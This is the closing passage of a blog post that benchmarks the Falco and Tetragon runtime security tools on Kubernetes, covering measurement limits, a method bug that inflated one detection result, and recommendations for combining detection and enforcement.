- **Short, steady loads.** The nginx phases ran for 30 and 60 seconds, but the exec and `dd` phases took only 2 to 3 and 1 to 7 seconds, three rounds each, on a 4 vCPU droplet. Treat those two percentages as indicative. It says nothing about a node with thousands of pods, long-running memory growth or event bursts large enough to drop events.
- **The kill of the `kubectl exec` shell produced no event in our export.** Tetragon killed the shell 5 times out of 5, but we found no matching event in the JSON file, while every other policy that blocked something left one. We did not find out why.

One method bug is worth telling, because it flattered a result. In our first attempt, the test script removed the dropped files right after each case, inside the case window, and tried to remove them even when they were not there. A failed `unlink` in `/usr/bin` is something Falco's incubating rule `Modify binary dirs` flags, so that rule fired in every window and made the incubating and sandbox rulesets look like they caught the shell from the web process. We stopped that run, moved the cleanup 2 seconds after each case, outside the window, made it remove only files that exist, and ran everything again. The extra rulesets went from "caught" to 0 of 10 on that case. The cleanup's own alerts now show up separately in the summary (10 `Modify binary dirs` alerts outside every window), and no other configuration had any.

## Which one to use

They are closer to two layers than to two competitors.

- **If you have nothing today, install Falco with its default rules.** It is the only one of the two that catches real attack patterns on day one with no policy work, it costs a flat 12 to 15% on syscall-heavy work and about 30 microseconds on the mean request at normal load, and its alerts come with a rule name, a priority and a sentence a human can read.
- **Write custom Falco rules for your own threat model.** Our three rules are 23 lines of YAML in total and closed the three gaps. The incubating and sandbox rulesets are not a shortcut: they caught more, but they doubled the agent's CPU at full load and alerted on our own host processes while nothing was attacking.
- **Use Tetragon when you need to stop something, not only see it.** Scope enforcement policies to the pods that should never do a thing (this web pod never needs a shell, never writes into `/usr/bin`, never dials out from `/tmp`) and use `Override` where you need the operation itself to fail. Test every enforcement policy against the real image, the way we did, because the gaps we found (a handshake that still completes, an empty file, a libc that uses a different syscall) do not show up in the policy YAML.
- **Be careful with hooks that run on every read and write.** `security_file_permission` is the obvious place to watch file access, and it cost us 81% on small I/O. A hook that fires less often, such as `tcp_connect`, cost under 1% here; we did not measure an open-time file policy, so measure yours before you roll it out to busy nodes. For other eBPF tools measured the same way, see our [service mesh overhead measurements](/posts/service-mesh-sidecars-vs-ambient-overhead-measured), which include Cilium, and [what two eBPF observability agents cost a node](/posts/ebpf-agent-overhead-measured).

Running both is a real option: Falco for broad detection with readable alerts, Tetragon for a few narrow, tested enforcement policies on the workloads that matter. If you want to see why these controls matter in the first place, the [container escape simulator](/games/docker-escape) walks through six `docker run` flags that hand an attacker the host, and the [Kubernetes security checklist](/checklists/kubernetes-security) covers the build-time and admission-time controls that should sit in front of any runtime tool. For the syscall-filtering layer under all of this, see [recording seccomp profiles with the Security Profiles Operator](/posts/security-profiles-operator-seccomp-boundary).
